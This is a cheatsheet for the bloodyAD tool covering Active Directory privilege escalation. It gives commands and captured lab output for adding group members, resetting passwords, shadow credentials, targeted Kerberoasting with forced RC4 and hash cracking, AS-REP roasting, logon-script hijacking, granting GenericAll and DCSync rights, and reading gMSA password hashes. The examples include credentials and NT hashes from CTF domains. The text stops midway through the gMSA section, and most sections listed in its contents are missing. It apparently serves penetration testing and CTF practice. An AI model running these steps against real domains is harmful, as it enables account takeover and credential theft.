<p align="center"><img src="assets/bloodyad-banner.svg" alt="A cat leaving red paw prints along an attack path from a user to a group to the domain"></p>

# BloodyAD Cheatsheet

A cheatsheet for abusing Active Directory ACLs and attributes with bloodyAD, from reading objects to taking over accounts, groups, gMSAs, delegation and DNS.

- **GitHub:** https://github.com/CravateRouge/bloodyAD
- **Wiki:** https://github.com/CravateRouge/bloodyAD/wiki/User-Guide

## Table of Contents

1. [Checklist](#checklist)
2. [Rights Overview](#rights-overview)
3. [Reading the Output](#reading-the-output)
   - [get writable](#get-writable)
   - [userAccountControl](#useraccountcontrol)
4. [Setup](#setup)
   - [Installation](#installation)
   - [Basic Usage](#basic-usage)
5. [Enumeration](#enumeration)
   - [Read an Object](#read-an-object)
   - [Read One Attribute](#read-one-attribute)
   - [Find Writable Objects](#find-writable-objects)
   - [LDAP Search](#ldap-search)
   - [Collect BloodHound Data](#collect-bloodhound-data)
   - [More Enumeration](#more-enumeration)
6. [Groups](#groups)
   - [Add a Member](#add-a-member)
   - [Remove a Member](#remove-a-member)
   - [Change the Group Type](#change-the-group-type)
7. [Account Takeover](#account-takeover)
   - [Change a Password](#change-a-password)
   - [Shadow Credentials](#shadow-credentials)
   - [Targeted Kerberoast](#targeted-kerberoast)
   - [AS-REP Roast](#as-rep-roast)
   - [Enable a Disabled Account](#enable-a-disabled-account)
   - [Logon Hours](#logon-hours)
   - [Logon Script](#logon-script)
8. [ACL Abuse](#acl-abuse)
   - [WriteOwner](#writeowner)
   - [GenericAll](#genericall)
   - [GenericAll on an OU](#genericall-on-an-ou)
   - [Across a Trust With SIDs](#across-a-trust-with-sids)
   - [DCSync Rights](#dcsync-rights)
9. [gMSA](#gmsa)
   - [Read the gMSA Password](#read-the-gmsa-password)
   - [Add Yourself to a gMSA](#add-yourself-to-a-gmsa)
   - [Raw Password Blob](#raw-password-blob)
10. [Delegation](#delegation)
    - [MachineAccountQuota](#machineaccountquota)
    - [Create a Computer Account](#create-a-computer-account)
    - [Resource Based Constrained Delegation](#resource-based-constrained-delegation)
    - [Constrained Delegation](#constrained-delegation)
    - [Unconstrained Delegation](#unconstrained-delegation)
    - [Move an SPN](#move-an-spn)
11. [ADCS Helpers](#adcs-helpers)
    - [Change the UPN](#change-the-upn)
    - [Change the Mail](#change-the-mail)
    - [altSecurityIdentities (ESC14)](#altsecurityidentities-esc14)
    - [Edit a Certificate Template](#edit-a-certificate-template)
12. [DNS](#dns)
    - [Add a DNS Record](#add-a-dns-record)
    - [Kerberos Relay Record](#kerberos-relay-record)
13. [Deleted Objects](#deleted-objects)
    - [Find Deleted Objects](#find-deleted-objects)
    - [Restore a Deleted Object](#restore-a-deleted-object)
14. [Domain Escalation](#domain-escalation)
    - [BadSuccessor (dMSA)](#badsuccessor-dmsa)
    - [RODC Password Replication](#rodc-password-replication)
15. [Gotchas](#gotchas)
    - [Refresh Your Ticket](#refresh-your-ticket)
    - [Hashes With Kerberos](#hashes-with-kerberos)
    - [adminCount and Inheritance](#admincount-and-inheritance)
    - [Protected Accounts](#protected-accounts)
    - [Minimum Password Age](#minimum-password-age)
16. [Resources](#resources)
17. [Practice](#practice)

## Placeholders

| Placeholder | Meaning |
|---|---|
| `$username / $password` | credentials of the user you control |
| `$hash` | NT hash, used as `-p :$hash` |
| `$domain` | domain name |
| `$dc` | hostname of the domain controller (an IP works too without Kerberos) |
| `$target` | the object you act on: a sAMAccountName, a DN or a SID |
| `$group` | group name, DN or SID |
| `$DN` | distinguished name, for example `OU=IT,DC=domain,DC=local` |
| `$victim` | a user you can write to, used for the ADCS tricks |
| `$gmsa` | sAMAccountName of a gMSA, ending with `$` |
| `$attacker_ip` | your IP |

Every command also works with `-p :$hash` instead of a password, and with `-k` for Kerberos.

## Checklist

- Run [Find Writable Objects](#find-writable-objects) with every user you compromise, BloodHound does not show everything
- Match each right to a command with the [Rights Overview](#rights-overview)
- Rights on a group: [Add a Member](#add-a-member), then get a new ticket ([Refresh Your Ticket](#refresh-your-ticket))
- Rights on a user: [Shadow Credentials](#shadow-credentials) first since it keeps the password, then [Targeted Kerberoast](#targeted-kerberoast), then [Change a Password](#change-a-password)
- Rights on an OU: [GenericAll on an OU](#genericall-on-an-ou), and check `adminCount` on the users inside
- A disabled target: [Enable a Disabled Account](#enable-a-disabled-account)
- Rights on a computer: [Resource Based Constrained Delegation](#resource-based-constrained-delegation)
- `CREATE_CHILD` on a DNS zone: [Add a DNS Record](#add-a-dns-record)
- Write access to `userPrincipalName`, `mail` or `altSecurityIdentities`: [ADCS Helpers](#adcs-helpers)
- A user you expected is missing: [Deleted Objects](#deleted-objects)

## Rights Overview

| Right (BloodHound edge) | What it gives you | Section |
|---|---|---|
| AddSelf, AddMember | add yourself or anyone to the group | [Add a Member](#add-a-member) |
| ForceChangePassword | reset the password without knowing the old one | [Change a Password](#change-a-password) |
| GenericWrite on a user | write most attributes: key credentials, SPN, UAC flags, logon script | [Shadow Credentials](#shadow-credentials), [Targeted Kerberoast](#targeted-kerberoast), [AS-REP Roast](#as-rep-roast), [Logon Script](#logon-script) |
| GenericAll on a user | everything above plus a password reset | [Account Takeover](#account-takeover) |
| GenericAll on a group | add members | [Add a Member](#add-a-member) |
| GenericAll on an OU | full control of the objects inside, through inheritance | [GenericAll on an OU](#genericall-on-an-ou) |
| WriteOwner | make yourself the owner, then give yourself GenericAll | [WriteOwner](#writeowner) |
| WriteDacl | give yourself GenericAll, or DCSync rights on the domain | [GenericAll](#genericall), [DCSync Rights](#dcsync-rights) |
| ReadGMSAPassword | read the NT hash of a gMSA | [Read the gMSA Password](#read-the-gmsa-password) |
| GenericWrite on a gMSA | add yourself to the readers of its password | [Add Yourself to a gMSA](#add-yourself-to-a-gmsa) |
| GenericWrite on a computer | write `msDS-AllowedToActOnBehalfOfOtherIdentity` | [Resource Based Constrained Delegation](#resource-based-constrained-delegation) |
| SeEnableDelegationPrivilege | set constrained or unconstrained delegation on an account you control | [Constrained Delegation](#constrained-delegation), [Unconstrained Delegation](#unconstrained-delegation) |
| CreateChild on an OU | create a dMSA that inherits a target's privileges | [BadSuccessor (dMSA)](#badsuccessor-dmsa) |
| CreateChild on a DNS zone | add DNS records, every authenticated user has it by default | [Add a DNS Record](#add-a-dns-record) |

## Reading the Output

### get writable

| Field | Meaning |
|---|---|
| `permission: WRITE` | you can write some attributes of the object, add `--detail` to see which |
| `permission: CREATE_CHILD` | you can create objects under it (users in an OU, records in a DNS zone) |
| `OWNER: WRITE` | you can take ownership, see [WriteOwner](#writeowner) |
| `DACL: WRITE` | you can edit the permissions, see [GenericAll](#genericall) |
| `<attribute>: WRITE` | with `--detail`, the exact attributes you can write |
| `CN=S-1-5-11,CN=ForeignSecurityPrincipals` | Authenticated Users, shows up for every user, ignore it |
| `DC=<domain>,CN=MicrosoftDNS,...` with `CREATE_CHILD` | the default right to add DNS records, see [DNS](#dns) |
| `...\0ADEL:<guid>,CN=Deleted Objects` | a deleted object you can write to, see [Deleted Objects](#deleted-objects) |

### userAccountControl

| Flag | Meaning |
|---|---|
| `ACCOUNTDISABLE` | the account cannot log on, remove it with [Enable a Disabled Account](#enable-a-disabled-account) |
| `DONT_REQ_PREAUTH` | AS-REP roastable, see [AS-REP Roast](#as-rep-roast) |
| `TRUSTED_FOR_DELEGATION` | unconstrained delegation |
| `TRUSTED_TO_AUTH_FOR_DELEGATION` | constrained delegation with protocol transition, the account can impersonate anyone with S4U2Self |
| `NOT_DELEGATED` | the account cannot be impersonated through delegation |
| `DONT_EXPIRE_PASSWORD` | the password never expires |
| `WORKSTATION_TRUST_ACCOUNT` | a computer account |

## Setup

### Installation

Using uv

```
uv tool install bloodyAD
```

Using pipx

```
pipx install bloodyAD
```

From GitHub, for features not released yet

```
uv tool install git+https://github.com/CravateRouge/bloodyAD
```

### Basic Usage

Every command starts the same way, then picks an action (`get`, `set`, `add`, `remove`) and a subcommand.

```
bloodyAD --host $dc -d $domain -u $username -p $password <action> <subcommand>
```

- `get`: `object`, `search`, `writable`, `membership`, `children`, `trusts`, `dnsDump`, `bloodhound`
- `set`: `object`, `owner`, `password`, `restore`
- `add`: `groupMember`, `genericAll`, `shadowCredentials`, `uac`, `rbcd`, `dcsync`, `computer`, `user`, `dnsRecord`, `gmsaGroup`, `badSuccessor`
- `remove`: `groupMember`, `genericAll`, `shadowCredentials`, `uac`, `rbcd`, `dcsync`, `dnsRecord`, `object`

Authentication options

| Option | Use |
|---|---|
| `-p :$hash` | pass the NT hash instead of a password |
| `-k` | Kerberos with the ticket in `KRB5CCNAME`, or with `-p` to request a fresh one |
| `-k ccache=$file` | Kerberos with a specific ccache |
| `-f rc4` | the value given to `-p` is an NT hash, used with `-k` |
| `-c $key:$cert` | Schannel with a certificate, or PKINIT with `-k` |
| `-s` | LDAPS instead of LDAP |
| `--dc-ip` | the DC IP when `--host` does not resolve |

## Enumeration

### Read an Object

Prints every attribute of a user, group, computer or any object. Check `userAccountControl`, `memberOf`, `servicePrincipalName` and `description`.

```
bloodyAD --host $dc -d $domain -u $username -p $password get object $target
```

```
$ bloodyAD --host 10.10.123.27 -d dc.redelegate.vl -u helen.frost -p P@ssword1 get object administrator

distinguishedName: CN=Administrator,CN=Users,DC=redelegate,DC=vl
accountExpires: 1601-01-01 00:00:00+00:00
adminCount: 1
badPasswordTime: 2024-10-19 08:24:34.093144+00:00
cn: Administrator
dSCorePropagationData: 2024-10-20 11:55:18+00:00
description: Built-in account for administering the computer/domain
...
userAccountControl: NORMAL_ACCOUNT; DONT_EXPIRE_PASSWORD; NOT_DELEGATED
...
```

`NOT_DELEGATED` means Administrator cannot be impersonated in the [Constrained Delegation](#constrained-delegation) attack, so pick another Domain Admin.

Writeup: [Redelegate](https://seriotonctf.github.io/Redelegate-Vulnlab/)

### Read One Attribute

`--attr` takes a comma separated list. Use it to confirm a change.

```
bloodyAD --host $dc -d $domain -u $username -p $password get object $target --attr $attribute
```

```
$ bloodyAD --host dc01.scepter.htb -d scepter.htb -u a.carter -p Welcome1 get object h.brown --attr altSecurityIdentities

distinguishedName: CN=h.brown,CN=Users,DC=scepter,DC=htb
altSecurityIdentities: X509:<RFC822>h.brown@scepter.htb
```

### Find Writable Objects

Lists every object your user can modify. It catches rights that BloodHound misses, like write access to single attributes and DNS zones.

```
bloodyAD --host $dc -d $domain -u $username -p $password get writable
```

```
$ bloodyAD --host 10.253.163.14 -d exit13.bou -u iis_svc -p '<REDACTED>' get writable

distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=exit13,DC=bou
permission: WRITE

distinguishedName: OU=IT,OU=EXIT13,DC=exit13,DC=bou
permission: CREATE_CHILD; WRITE
OWNER: WRITE
DACL: WRITE

distinguishedName: CN=iis_svc,OU=IT,OU=EXIT13,DC=exit13,DC=bou
permission: CREATE_CHILD; WRITE
OWNER: WRITE
DACL: WRITE

distinguishedName: CN=lucas.morau,OU=IT,OU=EXIT13,DC=exit13,DC=bou
permission: CREATE_CHILD; WRITE
OWNER: WRITE
DACL: WRITE

distinguishedName: DC=exit13.bou,CN=MicrosoftDNS,DC=DomainDnsZones,DC=exit13,DC=bou
permission: CREATE_CHILD

distinguishedName: DC=_msdcs.exit13.bou,CN=MicrosoftDNS,DC=ForestDnsZones,DC=exit13,DC=bou
permission: CREATE_CHILD
```

Writeup: [GameMaster](https://seriotonctf.github.io/GameMaster-Kenolab/)

Add `--detail` to see the exact attributes you can write

```
bloodyAD --host $dc -d $domain -u $username -p $password get writable --detail
```

```
$ bloodyAD --host dc01.scepter.htb --domain scepter.htb -s -k -u 'h.brown' -s get writable --detail

distinguishedName: CN=p.adams,OU=Helpdesk Enrollment Certificate,DC=scepter,DC=htb
altSecurityIdentities: WRITE
```

Useful filters: `--otype useronly`, `--otype computer`, `--right CHILD`, `--partition DOMAIN`.

### LDAP Search

Runs any LDAP filter. `--base` limits it to an OU or another partition, `--attr` picks the attributes.

```
bloodyAD --host $dc -d $domain -u $username -p $password get search --base $DN --filter $filter --attr $attributes
```

Users in an OU with their `adminCount` and groups

```
$ bloodyAD --host 10.253.163.14 -d exit13.bou -u iis_svc -p '<REDACTED>' get search --base 'OU=IT,OU=EXIT13,DC=exit13,DC=bou' --filter '(objectClass=user)' --attr sAMAccountName,adminCount,memberOf

distinguishedName: CN=iis_svc,OU=IT,OU=EXIT13,DC=exit13,DC=bou
sAMAccountName: iis_svc

distinguishedName: CN=sophie.lenoir,OU=IT,OU=EXIT13,DC=exit13,DC=bou
adminCount: 1
memberOf: CN=Remote_Access,OU=IT,OU=EXIT13,DC=exit13,DC=bou
sAMAccountName: sophie.lenoir
...[snip]...
distinguishedName: CN=lucas.morau,OU=IT,OU=EXIT13,DC=exit13,DC=bou
memberOf: CN=Remote_Access,OU=IT,OU=EXIT13,DC=exit13,DC=bou
sAMAccountName: lucas.morau
```

Writeup: [GameMaster](https://seriotonctf.github.io/GameMaster-Kenolab/)

The CAs of the domain and the templates they publish, from the Configuration partition

```
$ bloodyAD -d 'ping.htb' -u 'R.Martinelli@pong.htb' -k --host 'dc1.ping.htb' --dc-ip 10.129.44.172 get search --base 'CN=Configuration,DC=ping,DC=htb' --filter '(objectClass=pKIEnrollmentService)' --attr 'cn,dNSHostName,certificateTemplates,displayName'

distinguishedName: CN=ping-DC1-CA,CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb
certificateTemplates: SmartcardAuthentication; TemporaryWinRM; DirectoryEmailReplication; DomainControllerAuthentication; KerberosAuthentication; EFSRecovery; EFS; DomainController; WebServer; Machine; User; SubCA; Admin
cn: ping-DC1-CA
dNSHostName: dc1.ping.htb
displayName: ping-DC1-CA
```

Add `--resolve-sd` to turn `nTSecurityDescriptor` into readable permissions.

### Collect BloodHound Data

Collects BloodHound data over LDAP only, handy when no other collector works through your tunnel.

```
bloodyAD --host $dc -d $domain -u $username -p $password get bloodhound
```

```
$ bloodyAD -d pong.htb -u c.roberts -k --host DC2.pong.htb --dc-ip 192.168.2.2 get bloodhound
[+] Connecting to LDAP server
[+] Connected to LDAP serrver
Dumping schema: 2it [00:00,  5.33it/s]
Generating lookuptable: 96it [00:00, 102.83it/s]
...[snip]...
[+] Bloodhound data saved to 20260426T192924_Bloodhound.zip
```

### More Enumeration

```
$ bloodyAD --host $dc -d $domain -u $username -p $password get membership $target
$ bloodyAD --host $dc -d $domain -u $username -p $password get children --otype computer
$ bloodyAD --host $dc -d $domain -u $username -p $password get trusts
$ bloodyAD --host $dc -d $domain -u $username -p $password get dnsDump
```

- `membership`: every group the target is in, nested groups included
- `children`: objects under a container, filtered by type
- `trusts`: domain and forest trusts
- `dnsDump`: every DNS record readable by your user

## Groups

### Add a Member

Works with AddSelf, AddMember or GenericAll on the group. The new rights only apply to tickets requested after the change, see [Refresh Your Ticket](#refresh-your-ticket).

```
bloodyAD --host $dc -d $domain -u $username -p $password add groupMember $group $member
```

```
$ bloodyAD --host 10.10.112.106 -d retro2.vl -u 'ADMWS01$' -p 'Passw0rd1' add groupMember 'SERVICES' 'ldapreader'
[+] ldapreader added to SERVICES
```

A machine account with Kerberos

```
$ bloodyAD --host dc.rustykey.htb -d rustykey.htb -u 'it-computer3$' -k add groupMember helpdesk 'it-computer3$'
[+] it-computer3$ added to helpdesk
```

Writeups: [Retro2](https://seriotonctf.github.io/Retro2-Vulnlab/), [AKTIVKATALOG](https://seriotonctf.github.io/AKTIVKATALOG-2-Hack-lu-CTF-2025/)

### Remove a Member

AddMember also lets you remove members. Use it to take a group out of a restrictive group, like one that is in Protected Users.

```
bloodyAD --host $dc -d $domain -u $username -p $password remove groupMember $group $member
```

```
$ bloodyAD --host dc.rustykey.htb -d rustykey.htb -u 'it-computer3$' -k remove groupMember 'PROTECTED OBJECTS' IT
[-] IT removed from PROTECTED OBJECTS
```

### Change the Group Type

A global group cannot contain users from another domain, a domain local group can. `-2147483644` is a security group with domain local scope. Change the type, then add the foreign user by SID.

```
bloodyAD --host $dc -d $domain -u $username -p $password set object $group groupType -v -2147483644
```

```
$ bloodyAD -d pong.htb -u c.roberts -k --host DC2.pong.htb --dc-ip 192.168.2.2 set object 'CN=gMSA Managers,CN=Users,DC=pong,DC=htb' groupType -v -2147483644
[+] CN=gMSA Managers,CN=Users,DC=pong,DC=htb's groupType has been updated
```

```
$ bloodyAD -d pong.htb -u c.roberts -k --host DC2.pong.htb --dc-ip 192.168.2.2 add groupMember 'S-1-5-21-2410575906-3092493790-2123333151-1104' 'S-1-5-21-750635624-2058721901-1932338391-2617'
[+] S-1-5-21-750635624-2058721901-1932338391-2617 added to S-1-5-21-2410575906-3092493790-2123333151-1104
```

```
$ bloodyAD -d pong.htb -u c.roberts -k --host DC2.pong.htb --dc-ip 192.168.2.2 get object 'CN=gMSA Managers,CN=Users,DC=pong,DC=htb' --attr groupType,member

distinguishedName: CN=gMSA Managers,CN=Users,DC=pong,DC=htb
groupType: -2147483644
member: CN=S-1-5-21-750635624-2058721901-1932338391-2617,CN=ForeignSecurityPrincipals,DC=pong,DC=htb
```

## Account Takeover

### Change a Password

Works with ForceChangePassword or GenericAll. It is loud and locks the real user out, so prefer [Shadow Credentials](#shadow-credentials) when you can.

```
bloodyAD --host $dc -d $domain -u $username -p $password set password $target $new_password
```

```
$ bloodyAD --host dc01.sequel.htb -d sequel.htb -u ryan -p WqSZAF6CysDQbGb3 set password ca_svc P@ssw0rd
[+] Password changed successfully!
```

Reset a machine account password

```
$ bloodyAD --host dc01.hack.lu -d hack.lu -u maja.lindgren -p 'Z4f8hF2t#K3HJsfGJX!&' set password dc01$ P@ssw0rd
[+] Password changed successfully!
```

Writeups: [Redelegate](https://seriotonctf.github.io/Redelegate-Vulnlab/), [AKTIVKATALOG](https://seriotonctf.github.io/AKTIVKATALOG-2-Hack-lu-CTF-2025/)

### Shadow Credentials

Writes a key you control into the target's `msDS-KeyCredentialLink`, then authenticates with PKINIT and gives you a TGT and the NT hash. Needs GenericWrite on the target and a DC with a certificate for PKINIT. The password stays the same.

```
bloodyAD --host $dc -d $domain -u $username -p $password add shadowCredentials $target
```

```
$ bloodyAD --host dc01.logging.htb -d logging.htb -u svc_recovery -p 'Em3rg3ncyPa$$2026' -k  add shadowCredentials 'MSA_HEALTH$'
[+] KeyCredential generated with following sha256 of RSA key: fbc987a526357cea699276a7420be307fceac99b5807d2ae21e724998f0107bb
[+] TGT stored in ccache file msa_health_cG.ccache

NT: 603fc24ee01a9409f83c9d1d701485c5
```

Clean up afterwards

```
bloodyAD --host $dc -d $domain -u $username -p $password remove shadowCredentials $target
```

### Targeted Kerberoast

With WriteSPN or GenericWrite on a user, give it an SPN, request a service ticket and crack it offline. [targetedKerberoast.py](https://github.com/ShutdownRepo/targetedKerberoast) does all of it in one command, bloodyAD does it by hand.

```
bloodyAD --host $dc -d $domain -u $username -p $password set object $target servicePrincipalName -v 'http/meow'
```

```
$ bloodyAD --host dc01.tombwatcher.htb -d tombwatcher.htb -u henry -p 'H3nry_987TGV!' set object alfred servicePrincipalName -v 'tombwatcher/meow'
[+] alfred's servicePrincipalName has been updated
```

Then request the ticket with `netexec ldap $dc -u $username -p $password --kerberoasting hashes.txt`, and remove the SPN when you are done. `set object` with no `-v` clears the attribute.

```
$ bloodyAD -d tombwatcher.htb -u henry -p 'H3nry_987TGV!' --host dc01.tombwatcher.htb set object alfred servicePrincipalName
[+] alfred's servicePrincipalName has been updated
```

#### Force RC4

When the account only allows AES, you get a `$krb5tgs$18$` hash, which is slow to crack. Set `msDS-SupportedEncryptionTypes` to `4` (RC4 only) and request the ticket again to get a `$krb5tgs$23$` hash.

```
bloodyAD --host $dc -d $domain -u $username -p $password set object $target msDS-SupportedEncryptionTypes -v 4
```

```
$ targetedKerberoast.py -d hsm-defense.local -u oscar.mazerath -k --no-pass --dc-host DC.hsm-defense.local --request-user ryan.cole
[*] Starting kerberoast attacks
[*] Attacking user (ryan.cole)
[+] Printing hash for (ryan.cole)
$krb5tgs$18$ryan.cole$HSM-DEFENSE.LOCAL$*hsm-defense.local/ryan.cole*$f2d0bf244bcd06edbc357221$dac2936f4142da7d485332be...[snip]
```

```
$ bloodyAD -H DC.hsm-defense.local -d hsm-defense.local -k set object ryan.cole msDS-SupportedEncryptionTypes -v 4
[+] ryan.cole's msDS-SupportedEncryptionTypes has been updated
```

```
$ targetedKerberoast.py -d hsm-defense.local -u oscar.mazerath -k --no-pass --dc-host DC.hsm-defense.local --request-user ryan.cole
[*] Starting kerberoast attacks
[*] Attacking user (ryan.cole)
[+] Printing hash for (ryan.cole)
$krb5tgs$23$*ryan.cole$HSM-DEFENSE.LOCAL$hsm-defense.local/ryan.cole*$f58dd9813fde637a0cd9c0a4693a6b55$fce211e42b4a7fa1...[snip]
```

```
$ john hash --wordlist=/opt/seclists/Passwords/Leaked-Databases/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS-REP etype 23 [MD4 HMAC-MD5 RC4])
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
napalmcrack      (?)
1g 0:00:00:02 DONE (2026-12-05 13:32) 0.4202g/s 2185Kp/s 2185Kc/s 2185KC/s naphtalians..naomijenkins
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

### AS-REP Roast

With GenericWrite on a user, turn off Kerberos pre-authentication, then request an AS-REP and crack it with `GetNPUsers.py` or `netexec ldap --asreproast`.

```
bloodyAD --host $dc -d $domain -u $username -p $password add uac $target -f DONT_REQ_PREAUTH
```

```
$ bloodyAD --host dc01.vintage.htb -d 'vintage.htb' --dc-ip 10.129.119.100 -k add uac SVC_SQL -f DONT_REQ_PREAUTH
```

Put it back with `remove uac $target -f DONT_REQ_PREAUTH`.

### Enable a Disabled Account

A password reset on a disabled account works, but the login fails with `STATUS_ACCOUNT_DISABLED`. Remove the flag.

```
bloodyAD --host $dc -d $domain -u $username -p $password remove uac $target -f ACCOUNTDISABLE
```

```
$ bloodyAD --host dc.puppy.htb -d puppy.htb -u ant.edwards -p 'Antman2025!' set password adam.silver P@ssw0rd
[+] Password changed successfully!

$ netexec smb puppy.htb -u adam.silver -p P@ssw0rd
SMB         10.129.180.151  445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:False)
SMB         10.129.180.151  445    DC               [-] PUPPY.HTB\adam.silver:P@ssw0rd STATUS_ACCOUNT_DISABLED
```

```
$ bloodyAD --host dc.puppy.htb -d puppy.htb -u ant.edwards -p 'Antman2025!' remove uac 'adam.silver' -f ACCOUNTDISABLE
[-] ['ACCOUNTDISABLE'] property flags removed from adam.silver's userAccountControl
```

### Logon Hours

An empty `logonHours` blocks logons at any time, even on an enabled account. Copy the value of a working account, `////////////////////////////` in base64 means every hour of the week.

```
bloodyAD --host $dc -d $domain -u $username -p $password set object $target logonHours -v '////////////////////////////' --raw --b64
```

```
$ bloodyAD -d mirage.htb --host DC01.mirage.htb -u mark.bbond -p 1day@atime -k get object javier.mmarshall | grep -a -e userAccountControl -e logonHours
logonHours: 
userAccountControl: ACCOUNTDISABLE; NORMAL_ACCOUNT; DONT_EXPIRE_PASSWORD
```

```
$ bloodyAD -d mirage.htb --host DC01.mirage.htb -u mark.bbond -p 1day@atime -k set object javier.mmarshall logonHours -v '////////////////////////////' --b64
[!] Attribute encoding not supported for logonHours with bytes attribute type, using raw mode
[+] javier.mmarshall's logonHours has been updated
```

### Logon Script

`scriptPath` runs a script from the NETLOGON share every time the user logs on. Point it at a script you can write.

```
bloodyAD --host $dc -d $domain -u $username -p $password set object $DN scriptPath -v $file
```

```
$ bloodyAD -d "garfield.htb" --host "garfield.htb" -u "j.arbuckle" -p 'Th1sD4mnC4t!@1978' set object 'CN=Liz Wilson,CN=Users,DC=garfield,DC=htb' scriptPath -v 'printerDetect.bat'
[+] CN=Liz Wilson,CN=Users,DC=garfield,DC=htb's scriptPath has been updated
```

## ACL Abuse

### WriteOwner

The owner of an object can always edit its DACL. Make yourself the owner, then give yourself [GenericAll](#genericall).

```
bloodyAD --host $dc -d $domain -u $username -p $password set owner $target $username
```

```
$ bloodyAD --host dc01.haze.htb -d dc01.haze.htb -u "Haze-IT-Backup$" -p :735c02c6b2dc54c3c8c6891f55279ebc set owner "SUPPORT_SERVICES" Haze-IT-Backup$
[+] Old owner S-1-5-21-323145914-28650650-2368316563-512 is now replaced by Haze-IT-Backup$ on SUPPORT_SERVICES
```

### GenericAll

With WriteDacl or ownership, add a full control ACE for yourself.

```
bloodyAD --host $dc -d $domain -u $username -p $password add genericAll $target $username
```

```
$ bloodyAD -d sequel.htb --host 10.10.11.51 -u ryan -p WqSZAF6CysDQbGb3 set owner ca_svc ryan 
[+] Old owner S-1-5-21-548670397-972687484-3496335370-512 is now replaced by ryan on ca_svc
```

```
$ bloodyAD -d sequel.htb --host 10.10.11.51 -u ryan -p WqSZAF6CysDQbGb3 add genericAll ca_svc ryan
[+] ryan has now GenericAll on ca_svc
```

Remove it afterwards with `remove genericAll $target $username`.

### GenericAll on an OU

The ACE bloodyAD adds is inherited, so GenericAll on an OU gives you full control of the users, groups and computers inside it. Take over one of them next.

```
bloodyAD --host $dc -d $domain -u $username -p $password add genericAll $DN $username
```

```
$ bloodyAD -d rebound.htb -u oorend -p '1GR8t@$$4u' --host dc01.rebound.htb add genericAll 'OU=SERVICE USERS,DC=REBOUND,DC=HTB' oorend
[+] oorend has now GenericAll on OU=SERVICE USERS,DC=REBOUND,DC=HTB
```

```
$ bloodyAD -d rebound.htb -u oorend -p '1GR8t@$$4u' --host dc01.rebound.htb set password winrm_svc 'P@ssw0rd'
[+] Password changed successfully!
```

Users with `adminCount: 1` do not inherit it, see [adminCount and Inheritance](#admincount-and-inheritance).

### Across a Trust With SIDs

Names from another domain do not resolve, so pass SIDs for both the target and the trustee.

```
$ bloodyAD -d pong.htb -u c.roberts -k --host DC2.pong.htb --dc-ip 192.168.2.2 add genericAll 'S-1-5-21-2410575906-3092493790-2123333151-1104' 'S-1-5-21-750635624-2058721901-1932338391-2617'
[+] S-1-5-21-750635624-2058721901-1932338391-2617 has now GenericAll on S-1-5-21-2410575906-3092493790-2123333151-1104
```

### DCSync Rights

With WriteDacl on the domain object, give a user the replication rights, then dump hashes with `secretsdump.py`.

```
bloodyAD --host $dc -d $domain -u $username -p $password add dcsync $username
```

Remove them afterwards with `remove dcsync $username`.

## gMSA

### Read the gMSA Password

With ReadGMSAPassword, bloodyAD reads `msDS-ManagedPassword` and computes the NT hash.

```
bloodyAD --host $dc -d $domain -u $username -p $password get object $target --attr msDS-ManagedPassword
```

```
$ bloodyAD --host dc01.vintage.htb -d vintage.htb -k -u "fs01$" -p "P@ssw0rd" get object 'gMSA01$' --attr msDS-ManagedPassword

distinguishedName: CN=gMSA01,CN=Managed Service Accounts,DC=vintage,DC=htb
msDS-ManagedPassword.NTLM: aad3b435b51404eeaad3b435b51404ee:54311f0ed05b807a7aaf5943b595f224
msDS-ManagedPassword.B64ENCODED: c6qwf6x+EXiEYKGhCu/wTBcnp6hz3ppQG2uReaV8QV+JCaIhn2MobwBxF4Q6fd3W5P13wvh2Jf/Wp2WHsjIEjkbF0duDHoCBAK31Q+BoQg0eUHbsRcksNrkLcPtkZ5eUhK+TzgpXeFKt0VCOWFkAOStKE1H5PDfUGoC2xuP+Tceg7iV0IcMBaR8Db3U...[snip]
```

Use the hash with `-p :$hash`, or with `-k -f rc4` (see [Hashes With Kerberos](#hashes-with-kerberos)).

### Add Yourself to a gMSA

`msDS-GroupMSAMembership` decides who can read the gMSA password. With GenericWrite on the gMSA, add yourself, and bloodyAD reads the password right away.

```
bloodyAD --host $dc -d $domain -u $username -p $password add gmsaGroup $gmsa $username
```

```
$ bloodyAD --host dc01.logging.htb -d logging.htb -u svc_recovery -p 'Em3rg3ncyPa$$2026' -k  add gmsaGroup 'msa_health$' svc_recovery
[+] svc_recovery can now retrieve the password of msa_health$

distinguishedName: CN=msa_health,CN=Managed Service Accounts,DC=logging,DC=htb
msDS-ManagedPassword.NT: 946b33cc5505890cea9a4b5605b8cbd6
msDS-ManagedPassword.B64ENCODED: ToWejkhqeqlr592XZFJiywma3i8soUFD3iteOthcCSlHsMGebAsX+X51SbGJIKMgwiI/IK/EKMvoksip7g1j61wJGbnlKc4ICgUObogYVKKgejw9D1CyksBMh3dvPjxObcyBZSN4pHDRxkq3izw7BQpJcTYEdsnxHSNF6xAsEUvgG60YVHOgP9/HykJ...[snip]
```

On older versions without `gmsaGroup`, write the security descriptor yourself with your SID

```
$ bloodyAD --host dc01.logging.htb -d logging.htb -u svc_recovery -p 'Em3rg3ncyPa$$2026' -k  set object 'MSA_HEALTH$' msDS-GroupMSAMembership -v 'O:S-1-5-32-544D:(A;;0xf01ff;;;S-1-5-21-4020823815-2796529489-1682170552-2104)'
[+] MSA_HEALTH$'s msDS-GroupMSAMembership has been updated
```

### Raw Password Blob

`--raw` returns the blob as the DC sends it. Use it when you need `msDS-ManagedPasswordId` too, or when the gMSA is in another domain and you compute the hash yourself.

```
bloodyAD --host $dc -d $domain -u $username -p $password get search --filter '(sAMAccountName=$gmsa)' --attr 'msDS-ManagedPassword,msDS-ManagedPasswordId,sAMAccountName' --raw
```

```
$ bloodyAD -d 'pong.htb' -u 'c.roberts@ping.htb' -k --host 'dc2.pong.htb' --dc-ip 192.168.2.2 get search --filter '(sAMAccountName=Pong_gMSA$)' --attr 'msDS-ManagedPassword,msDS-ManagedPasswordId,sAMAccountName' --raw

distinguishedName: CN=Pong_gMSA,CN=Managed Service Accounts,DC=pong,DC=htb
msDS-ManagedPassword: AQAAACQCAAAQABIBFAIcAnhZG1ix0PWawJDVD5CKMgZ7hrJ18mTj...[snip]
